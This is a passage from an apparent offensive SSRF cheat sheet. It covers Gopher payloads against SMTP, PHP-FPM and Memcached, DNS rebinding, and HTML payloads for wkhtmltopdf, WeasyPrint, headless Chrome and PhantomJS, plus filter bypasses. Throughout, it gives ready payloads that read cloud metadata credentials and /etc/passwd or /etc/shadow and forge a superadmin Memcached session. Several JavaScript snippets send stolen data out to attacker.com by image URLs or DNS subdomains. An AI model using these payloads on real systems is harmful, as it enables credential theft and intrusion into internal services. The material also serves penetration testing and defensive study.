HELO attacker
MAIL FROM:<attacker@evil.com>
RCPT TO:<admin@target.com>
DATA
Subject: SSRF Test

You are vulnerable
.
QUIT
```

### 3.4 Gopher → FastCGI (PHP-FPM)

Execute PHP code via FastCGI protocol on port 9000:

```bash
# Use Gopherus:
python gopherus.py --exploit fastcgi
# Enter: /var/www/html/index.php
# Enter command: id
```

The generated payload sends a FastCGI `BEGIN_REQUEST` + `PARAMS` + `STDIN` that sets `PHP_VALUE` to `auto_prepend_file=php://input` and includes the command in the request body.

### 3.5 Gopher → Memcached

```
gopher://127.0.0.1:11211/_stats%0D%0A
gopher://127.0.0.1:11211/_get%20session:SESSIONID%0D%0A
gopher://127.0.0.1:11211/_set%20session:VICTIM%200%20900%2050%0D%0A{"user":"admin","role":"superadmin","id":1}%0D%0A
```

### 3.6 Gopher URL Encoding Rules

```
\r → %0D
\n → %0A
space → %20
/ → %2F (in path component; first / after host is literal)
_ after gopher://host:port/ → required prefix (discarded by protocol)
```

Double-encode if the SSRF endpoint URL-decodes once before fetching:
```
%0D%0A → %250D%250A
```

---

## 4. DNS REBINDING — DETAILED ATTACK FLOW

### 4.1 The Problem DNS Rebinding Solves

Many SSRF filters work by:
1. Resolving the hostname to an IP
2. Checking if the IP is internal/blocked
3. If allowed, making the HTTP request

DNS rebinding exploits the **time gap between steps 2 and 3**.

### 4.2 Attack Flow

```
1. Attacker controls DNS for evil.com
2. Victim app receives URL: http://evil.com/
3. App resolves evil.com → 1.2.3.4 (public IP, passes filter)
4. App makes HTTP request to evil.com
5. DNS TTL has expired; new resolution: evil.com → 127.0.0.1
6. HTTP library resolves again → gets 127.0.0.1
7. Request goes to 127.0.0.1 → internal resource accessed
```

### 4.3 TTL Manipulation

```
# Authoritative DNS server configuration:
# Response 1 (filter check): A 1.2.3.4, TTL=0
# Response 2 (actual request): A 127.0.0.1, TTL=0

# TTL=0 forces re-resolution on every request
# Some resolvers enforce minimum TTL (30s, 60s) — timing matters
```

### 4.4 Tools and Services

```bash
# rbndr.us — free DNS rebinding service
# Format: FIRST_IP.SECOND_IP.rbndr.us
# Example:
http://7f000001.01020304.rbndr.us/
# Alternates between 127.0.0.1 and 1.2.3.4

# ceye.io — DNS rebinding + OOB exfil
# singularity — full DNS rebinding attack framework
# https://github.com/nccgroup/singularity

# Custom authoritative DNS (Python):
# Use dnslib to serve alternating A records with TTL=0
```

### 4.5 DNS Rebinding vs TOCTOU

If the application resolves DNS **once** and uses the resolved IP directly, DNS rebinding won't work. Look for:

```
# Vulnerable pattern (two resolutions):
ip = dns_resolve(hostname)     # check
if not is_internal(ip): allow
response = http_get(hostname)  # use (re-resolves!)

# Not vulnerable (single resolution):
ip = dns_resolve(hostname)     # check
if not is_internal(ip): allow
response = http_get(ip)        # uses resolved IP directly
```

### 4.6 DNS Rebinding for IMDSv2 Bypass

```
# IMDSv2 blocks requests with X-Forwarded-For header
# But DNS rebinding hits from the instance itself:
1. SSRF reaches attacker-controlled DNS name
2. First resolution → public IP (passes filter)
3. Second resolution → 169.254.169.254
4. Request reaches IMDS from instance's own network → no X-Forwarded-For → success
```

---

## 5. PDF / SCREENSHOT GENERATOR SSRF

### 5.1 wkhtmltopdf

Converts HTML to PDF. Processes `<iframe>`, `<img>`, `<link>`, `<script>` tags — each triggers a server-side fetch.

```html
<!-- Direct SSRF -->
<iframe src="http://169.254.169.254/latest/meta-data/" width="800" height="600"></iframe>

<!-- Via image tag -->
<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">

<!-- Via CSS -->
<link rel="stylesheet" href="http://169.254.169.254/latest/user-data">

<!-- Via @import in style -->
<style>@import url('http://169.254.169.254/latest/meta-data/');</style>

<!-- Via redirect (if direct IP is blocked) -->
<iframe src="http://attacker.com/redirect?url=http://169.254.169.254/latest/meta-data/"></iframe>

<!-- JavaScript-based (if JS is enabled in wkhtmltopdf) -->
<script>
document.write('<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">');
</script>

<!-- Local file read -->
<iframe src="file:///etc/passwd" width="800" height="600"></iframe>
<script>
x=new XMLHttpRequest;
x.onload=function(){document.write(this.responseText)};
x.open("GET","file:///etc/passwd");
x.send();
</script>
```

### 5.2 WeasyPrint

Python HTML/CSS to PDF converter. Processes CSS `@import`, `url()`, `<link>`, `<img>`.

```html
<!-- CSS url() function -->
<link rel="attachment" href="file:///etc/passwd">

<!-- @font-face with url() -->
<style>
@font-face {
  font-family: 'exfil';
  src: url('http://169.254.169.254/latest/meta-data/');
}
</style>

<!-- attachment link (WeasyPrint specific — embeds file in PDF) -->
<link rel="attachment" href="file:///etc/shadow">
```

### 5.3 Chrome Headless / Puppeteer

```html
<!-- Standard fetch-based -->
<iframe src="http://169.254.169.254/latest/meta-data/"></iframe>

<!-- JavaScript SSRF (Chrome headless has full JS engine) -->
<script>
fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/')
  .then(r => r.text())
  .then(t => {
    document.body.innerText = t;
  });
</script>

<!-- WebSocket for port scanning -->
<script>
var ws = new WebSocket('ws://127.0.0.1:6379');
ws.onerror = function() { document.title = 'closed'; };
ws.onopen = function() { document.title = 'open'; };
</script>

<!-- DNS prefetch for OOB exfil -->
<link rel="dns-prefetch" href="//data.attacker.com">
```

### 5.4 PhantomJS (Legacy but Still Found)

```html
<script>
var page = require('webpage').create();
page.open('http://169.254.169.254/latest/meta-data/', function(status) {
  console.log(page.content);
  phantom.exit();
});
</script>
```

### 5.5 Detection Fingerprints

| Generator | User-Agent Pattern |
|---|---|
| wkhtmltopdf | `wkhtmltopdf`, `wkhtmltoimage` |
| Chrome Headless | `HeadlessChrome` |
| PhantomJS | `PhantomJS` |
| WeasyPrint | `WeasyPrint` |
| Puppeteer | `HeadlessChrome` (same as Chrome Headless) |

### 5.6 Exfiltration When Output Is Not Visible

If the PDF/screenshot doesn't show the fetched content directly:

```html
<!-- Exfiltrate via external request with data in URL -->
<script>
fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/')
  .then(r => r.text())
  .then(t => {
    new Image().src = 'http://attacker.com/exfil?data=' + btoa(t);
  });
</script>

<!-- Exfiltrate via DNS (longer data) -->
<script>
fetch('file:///etc/passwd')
  .then(r => r.text())
  .then(t => {
    var encoded = btoa(t).substring(0, 60);
    var img = new Image();
    img.src = 'http://' + encoded + '.attacker.com/';
  });
</script>
```

---

## 6. ADDITIONAL BYPASS TECHNIQUES

### 6.1 Open Redirect Chaining

```
http://trusted.com/redirect?url=http://169.254.169.254/latest/meta-data/
http://trusted.com/login?next=http://169.254.169.254/latest/meta-data/
```

If SSRF filter allows `trusted.com` and `trusted.com` has an open redirect → bypass.

### 6.2 URL Shorteners

```
# Create short URL pointing to metadata endpoint:
https://bit.ly/XXXXX → http://169.254.169.254/latest/meta-data/

# Filter sees: bit.ly (allowed domain)
# HTTP client follows redirect → internal IP
```

### 6.3 Enclosed Alphanumeric Characters

```
# Unicode enclosed letters that normalize to ASCII:
http://ⓔⓧⓐⓜⓟⓛⓔ.ⓒⓞⓜ → http://example.com
http://①②⑦.⓪.⓪.① → may resolve to 127.0.0.1

# Fullwidth characters:
http://１２７．０．０．１ (fullwidth digits)
```

### 6.4 CRLF Injection in SSRF

If the URL is used in a raw HTTP request:

```
http://attacker.com/%0D%0AHost:%20169.254.169.254%0D%0A
```

May inject additional headers or split the request to reach internal services.

### 6.5 Protocol Smuggling via HTTPS → HTTP Downgrade

Some libraries follow redirects from HTTPS to HTTP, losing TLS:

```
https://attacker.com/redirect → 302 → http://169.254.169.254/
```

If the filter only allows HTTPS URLs but the client follows HTTP redirects → bypass.
